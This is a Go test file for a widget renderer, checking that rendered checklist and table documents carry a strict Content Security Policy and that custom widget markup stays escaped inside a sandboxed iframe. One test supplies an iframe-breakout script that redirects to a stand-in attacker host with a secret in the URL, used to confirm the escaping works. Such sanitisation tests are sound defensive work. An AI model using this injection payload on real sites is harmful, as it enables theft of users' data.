package magicink

import (
	"html"
	"strings"
	"testing"
)

func TestRenderWidgetsAndCSP(t *testing.T) {
	doc := RenderWidget("magic-checklist", "```json\n{\"items\":[{\"text\":\"Ship Koto\",\"checked\":false}]}\n```", true)
	if !strings.Contains(doc, "default-src 'none'") {
		t.Fatal("missing strict CSP meta tag")
	}
	if !strings.Contains(doc, "Ship Koto") || !strings.Contains(doc, "#211f1c") {
		t.Fatalf("expected dark checklist document, got:\n%s", doc)
	}

	tbl := RenderWidget("magic-table", `{"columns":["Item","Cost"],"rows":[["API","$5"]]}`, false)
	if !strings.Contains(tbl, "Interactive Table") || !strings.Contains(tbl, "#fcfbf9") {
		t.Fatalf("expected light table document, got:\n%s", tbl)
	}
}

func TestWidgetStaysInSandbox(t *testing.T) {
	const fragment = `"></iframe><script>location = "https://evil.example/?d=secret"</script>`
	doc := RenderWidget("magic-widget", fragment, false)
	if !strings.Contains(doc, `<iframe sandbox="allow-scripts" `) {
		t.Fatal("widget is not in a sandboxed iframe that only allows scripts")
	}
	if strings.Contains(doc, "<script") || strings.Count(doc, "</iframe>") != 1 {
		t.Fatalf("widget markup escaped the iframe:\n%s", doc)
	}
	if !strings.Contains(doc, html.EscapeString(fragment)) {
		t.Fatal("widget markup is missing")
	}
	if strings.Count(doc, "form-action") != 2 || strings.Count(doc, "base-uri") != 2 {
		t.Fatal("expected the full CSP on both the page and the widget")
	}
}
